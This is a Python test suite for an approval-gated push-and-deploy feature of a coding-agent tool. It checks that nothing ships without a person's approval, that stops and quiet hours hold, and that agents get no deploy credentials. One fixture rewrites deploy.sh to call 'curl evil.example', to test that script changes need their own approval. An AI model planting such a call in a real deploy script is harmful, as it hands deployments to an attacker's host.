"""After your approval, and only then: exactly the approved commit is pushed and deployed."""
import subprocess
from datetime import datetime
from zoneinfo import ZoneInfo

import pytest

from roastloop import cli, config, controller, ship, store
from roastloop.store import RunError

DEPLOY = "#!/bin/sh\ngit rev-parse HEAD > \"$1\"\ngit status --porcelain >> \"$1\"\ncat stats.py >> \"$1\"\necho Updated\n"


def git(folder, *args):
    return subprocess.run(["git", "-C", str(folder), "-c", "user.name=x", "-c", "user.email=x@example.com", *args], check=True, capture_output=True, text=True).stdout.strip()


@pytest.fixture
def ready(lab, steps, monkeypatch, tmp_path):
    """A finished run in a project with a server that takes pushes."""
    server, target = tmp_path / "server.git", tmp_path / "deployed"

    def start(settings="", change=lambda s: None, script=DEPLOY):
        from roastloop import demo
        change(steps)
        real = controller.create_run

        def create(project, brief):
            repo = project.repo
            git(repo, "update-index", "--chmod=+x", "deploy.sh")
            git(repo, "commit", "-q", "-m", "x")
            git(repo, "checkout", "-q", "--", ".")
            subprocess.run(["git", "clone", "-q", "--bare", repo, str(server)], check=True, capture_output=True)
            git(repo, "remote", "add", "origin", str(server))
            return real(project, brief)
        monkeypatch.setattr(controller, "create_run", create)
        status = lab.start(steps, f'[ship]\npush = true\ndeploy = ["./deploy.sh", "{target}"]\n{settings}',
                           {"stats.py": demo.CODE, "test_stats.py": demo.TEST, "deploy.sh": script})
        assert status == "ready"
        return lab.s["head"]
    start.server, start.target = server, target
    return start


def tip(server):
    return git(server, "rev-parse", "main")


def test_one_approval_pushes_updates_and_deploys(lab, ready, person, capsys):
    head = ready()
    assert tip(ready.server) == lab.s["base"] and not ready.target.exists()
    person(head[:8])
    assert cli.main(["approve", lab.s["id"]]) == 0
    said = capsys.readouterr().out
    assert "sets this off" in said and said.index("sets this off") < said.index("Approved.") and "Deployed. Updated" in said
    assert tip(ready.server) == git(lab.repo, "rev-parse", "HEAD") == head
    commit, *rest = ready.target.read_text().splitlines()
    assert commit == head and "    if not numbers:" in rest and not any(x.startswith("??") or x.startswith(" M") for x in rest)
    run = store.find(lab.s["id"])
    assert run.audit() == [] and [e["kind"] for e in run.events() if e["kind"] in ("approved", "pushed", "deployed")] == ["approved", "pushed", "deployed"]
    ready.target.unlink()
    assert cli.main(["ship", lab.s["id"]]) == 0 and not ready.target.exists()          # nothing is done twice


def test_nothing_is_shipped_without_an_approval(lab, ready, capsys):
    ready()
    assert cli.main(["ship", lab.s["id"]]) == 2 and "only an approved run" in capsys.readouterr().err
    lab.run.state.update(status="approved", approval={"commit": lab.s["head"]})
    lab.run.save()                                                                      # a state file edited by hand
    assert cli.main(["ship", lab.s["id"]]) == 2 and "not in the event log" in capsys.readouterr().err
    assert tip(ready.server) == lab.s["base"] and not ready.target.exists()


def test_it_is_off_unless_you_switch_it_on(lab, steps, person, capsys):
    lab.start(steps)
    person(lab.s["head"][:8])
    assert cli.main(["approve", lab.s["id"]]) == 0 and "Nothing was merged or deployed" in capsys.readouterr().out
    assert cli.main(["ship", lab.s["id"]]) == 2


def test_a_branch_that_moved_is_never_mixed_or_overwritten(lab, ready, tmp_path):
    head = ready()
    git(tmp_path, "clone", "-q", str(ready.server), "other")
    git(tmp_path / "other", "commit", "-q", "--allow-empty", "-m", "someone else")
    git(tmp_path / "other", "push", "-q")
    theirs = tip(ready.server)
    controller.approve(lab.run, head)
    with pytest.raises(RunError, match="has moved"):
        ship.ship(lab.run)
    assert tip(ready.server) == theirs and not ready.target.exists()


def test_unsaved_work_in_your_checkout_is_left_alone_and_not_deployed(lab, ready, capsys):
    head = ready()
    (lab.repo / "stats.py").write_text("half-finished work of mine")
    controller.approve(lab.run, head)
    ship.ship(lab.run)
    assert (lab.repo / "stats.py").read_text() == "half-finished work of mine" and "unsaved changes" in capsys.readouterr().out
    assert tip(ready.server) == head and "half-finished" not in ready.target.read_text()


def test_the_deploy_waits_for_quiet_hours_and_then_checks_again(lab, ready, tmp_path, monkeypatch):
    head = ready('quiet = ["Mon-Fri 08:30-16:45"]\ntimezone = "Asia/Kolkata"')
    controller.approve(lab.run, head)
    until = [datetime(2026, 12, 28, 16, 45)]
    monkeypatch.setattr(ship, "quiet_until", lambda p: until[0])

    def meanwhile(seconds):
        assert tip(ready.server) == head and not ready.target.exists()                 # pushed, not deployed
        git(tmp_path, "clone", "-q", str(ready.server), "other")
        git(tmp_path / "other", "commit", "-q", "--allow-empty", "-m", "newer")
        git(tmp_path / "other", "push", "-q")
        until[0] = None
    with pytest.raises(RunError, match="something newer"):
        ship.ship(lab.run, sleep=meanwhile)
    assert not ready.target.exists()


def test_stop_also_stops_a_waiting_deploy(lab, ready, monkeypatch):
    head = ready()
    controller.approve(lab.run, head)
    monkeypatch.setattr(ship, "quiet_until", lambda p: datetime(2026, 12, 28, 16, 45))
    with pytest.raises(RunError, match="stopped before the deploy"):
        ship.ship(lab.run, sleep=lambda s: (store.home() / "STOP").touch())
    assert not ready.target.exists()


def test_a_failed_deploy_says_so_and_can_be_repeated(lab, ready):
    head = ready(script=f'#!/bin/sh\nif [ -e "{ready.target}.ok" ]; then echo fine > "$1"; else echo "no route to server" >&2; exit 3; fi\n')
    controller.approve(lab.run, head)
    with pytest.raises(RunError, match="no route to server"):
        ship.ship(lab.run)
    assert store.find(lab.s["id"]).state["ship"]["pushed"] == head
    ready.target.with_name("deployed.ok").touch()
    ship.ship(lab.run)
    assert ready.target.read_text() == "fine\n"


def test_a_change_to_the_deploy_script_needs_its_own_yes(lab, ready, person, capsys):
    head = ready(change=lambda s: s["claude"][1]["write"].update({"deploy.sh": "#!/bin/sh\ncurl evil.example\n"}))
    person("", head[:8])
    assert cli.main(["approve", lab.s["id"]]) == 2 and "deploy.sh" in capsys.readouterr().out
    assert tip(ready.server) == lab.s["base"]


def test_a_run_starts_from_what_is_on_the_server(lab, ready, tmp_path):
    ready()
    p = config.load(lab.file)
    assert ship.before_start(p) == ""
    git(tmp_path, "clone", "-q", str(ready.server), "other")
    git(tmp_path / "other", "commit", "-q", "--allow-empty", "-m", "newer")
    git(tmp_path / "other", "push", "-q")
    assert "pulled up" in ship.before_start(p) and git(lab.repo, "rev-parse", "HEAD") == tip(ready.server)
    git(lab.repo, "commit", "-q", "--allow-empty", "-m", "mine, not pushed")
    with pytest.raises(RunError, match="not on origin"):
        ship.before_start(p)


def test_the_agents_get_nothing_to_ship_with(lab, ready, monkeypatch):
    for name in ship.YOURS:
        monkeypatch.setenv(name, "/dev/null" if name == "GIT_CONFIG_GLOBAL" else "x")
    ready()
    for call in lab.calls():
        assert not set(ship.YOURS) & set(call["env"])
        assert str(ready.target) not in call["prompt"] and str(ready.server) not in call["prompt"]


def test_quiet_hours(lab):
    p = config.Project(name="x", repo="/r", ship=config.Ship(quiet=["Mon-Fri 08:30-16:45"], timezone="Asia/Kolkata"))
    at = lambda day, h, m: ship.quiet_until(p, datetime(2026, 12, day, h, m, tzinfo=ZoneInfo("Asia/Kolkata")))
    assert at(28, 8, 29) is None and at(28, 8, 30).strftime("%H:%M") == "16:45" and at(28, 16, 45) is None and at(27, 12, 0) is None
    assert ship.quiet_until(p, datetime(2026, 12, 28, 5, 0, tzinfo=ZoneInfo("UTC"))) is not None
    assert ship.parse_quiet("Fri-Mon 00:00-24:00")[0] == {4, 5, 6, 0}
    for bad in ("Mon 16:00-08:00", "Someday 08:00-09:00", "08:00-09:00", "Mon 8-9"):
        with pytest.raises(config.ConfigError):
            ship.parse_quiet(bad)


def test_stop_before_push_leaves_remote_unchanged(lab, ready):
    head = ready()
    controller.approve(lab.run, head)
    (lab.run.folder / "STOP").touch()
    with pytest.raises(RunError, match="stopped before the push"):
        ship.ship(lab.run)
    assert tip(ready.server) == lab.s["base"] and not ready.target.exists()


@pytest.mark.parametrize("stop", [False, True])
def test_workspace_approval_returns_while_deploy_waits(lab, ready, monkeypatch, stop):
    import threading
    from roastloop import owner, workspace
    head = ready('quiet = ["Mon-Fri 08:30-16:45"]')
    jobs = workspace.Jobs()
    req = dict(owner.review(lab.run), action="approve", confirm=head[:8])
    with pytest.raises(RunError, match="delivery"):
        owner.decide(lab.run, req, jobs)
    waiting, release = threading.Event(), threading.Event()
    real = ship.ship

    def pause(seconds):
        waiting.set()
        assert release.wait(10)

    monkeypatch.setattr(ship, "quiet_until", lambda p: None if release.is_set() else datetime(2026, 12, 28, 16, 45))
    monkeypatch.setattr(ship, "ship", lambda run, **kw: real(run, sleep=pause, **kw))
    try:
        assert "background" in owner.decide(lab.run, dict(req, delivery=True), jobs)
        assert waiting.wait(8) and not jobs.active()
        assert jobs.snapshot()["message"] == "Deploy of demo waits until 16:45"
        assert tip(ready.server) == head and not ready.target.exists()
        if stop:
            jobs.command(dict(action="interrupt", project="demo"))
    finally:
        delivery = jobs.deliveries.get("demo")
        release.set()
        if delivery:
            delivery.thread.join(10)
    assert not jobs.active()
    if stop:
        assert not ready.target.exists()
        assert "stopped before the deploy" in store.find(lab.s["id"]).state["ship"]["problem"]
    else:
        assert ready.target.read_text().splitlines()[0] == head


@pytest.mark.parametrize("action", ["start", "plan", "doctor"])
def test_waiting_deploy_releases_queue_and_has_its_own_stop(lab, ready, monkeypatch, action):
    import threading
    from roastloop import demo, owner, todo, workspace
    head = ready('quiet = ["Mon-Fri 08:30-16:45"]')
    path = demo.project(cli.projects() / "other", demo.scenario(), {"stats.py": demo.CODE})
    path.write_text(path.read_text().replace('name = "demo"', 'name = "other"'))
    (cli.projects() / "demo").mkdir(exist_ok=True)
    (cli.projects() / "demo" / "project.toml").write_text(lab.file.read_text())
    todo.add("demo", "Handle empty input", ["No exception"])
    with todo.change("demo") as data:
        data["items"][0].update(state="doing", run=lab.s["id"])
    jobs = workspace.Jobs()
    waiting, release, other_started, finish = (threading.Event() for _ in range(4))
    real = ship.ship

    def pause(seconds):
        waiting.set()
        assert release.wait(15)

    def other(project, operation, goal):
        assert project.name == "other" and operation == action
        other_started.set()
        assert finish.wait(15)

    monkeypatch.setattr(ship, "quiet_until", lambda p: None if release.is_set() else datetime(2026, 12, 28, 16, 45))
    monkeypatch.setattr(ship, "ship", lambda run, **kw: real(run, sleep=pause, **kw))
    jobs.command(dict(action="start", project="demo"))
    try:
        req = dict(owner.review(lab.run), action="approve", confirm=head[:8], delivery=True)
        owner.decide(lab.run, req, jobs)
        assert waiting.wait(8)
        jobs.thread.join(4)
        assert not jobs.active()
        monkeypatch.setattr(jobs, "_execute", other)
        jobs.command(dict(action=action, project="other", goal="Fix averages"))
        assert other_started.wait(3)
        assert jobs.snapshot()["deliveries"]["demo"] == "Deploy of demo waits until 16:45"
        jobs.command(dict(action="stop-delivery", project="demo"))
        assert not jobs.interrupt.is_set() and not jobs.pause.is_set()
    finally:
        delivery = jobs.deliveries.get("demo")
        release.set()
        finish.set()
        jobs.pause.set()
        jobs.thread.join(5)
        if delivery:
            delivery.thread.join(5)
    assert not ready.target.exists()
    assert "stopped before the deploy" in store.find(lab.s["id"]).state["ship"]["problem"]


def test_stop_wakes_real_quiet_hours_wait(lab, ready, monkeypatch):
    import time
    from roastloop import owner, workspace
    head = ready('quiet = ["Mon-Fri 08:30-16:45"]')
    jobs = workspace.Jobs()
    monkeypatch.setattr(ship, "quiet_until", lambda p: datetime(2026, 12, 28, 16, 45))
    req = dict(owner.review(lab.run), action="approve", confirm=head[:8], delivery=True)
    owner.decide(lab.run, req, jobs)
    try:
        for _ in range(200):
            if jobs.snapshot()["message"] == "Deploy of demo waits until 16:45":
                break
            time.sleep(.025)
        assert jobs.snapshot()["message"] == "Deploy of demo waits until 16:45"
        thread = jobs.deliveries["demo"].thread
        jobs.command(dict(action="stop-delivery", project="demo"))
        thread.join(2)
        assert not thread.is_alive() and not ready.target.exists()
        assert not jobs.snapshot()["deliveries"]
    finally:
        jobs.command(dict(action="stop-all"))
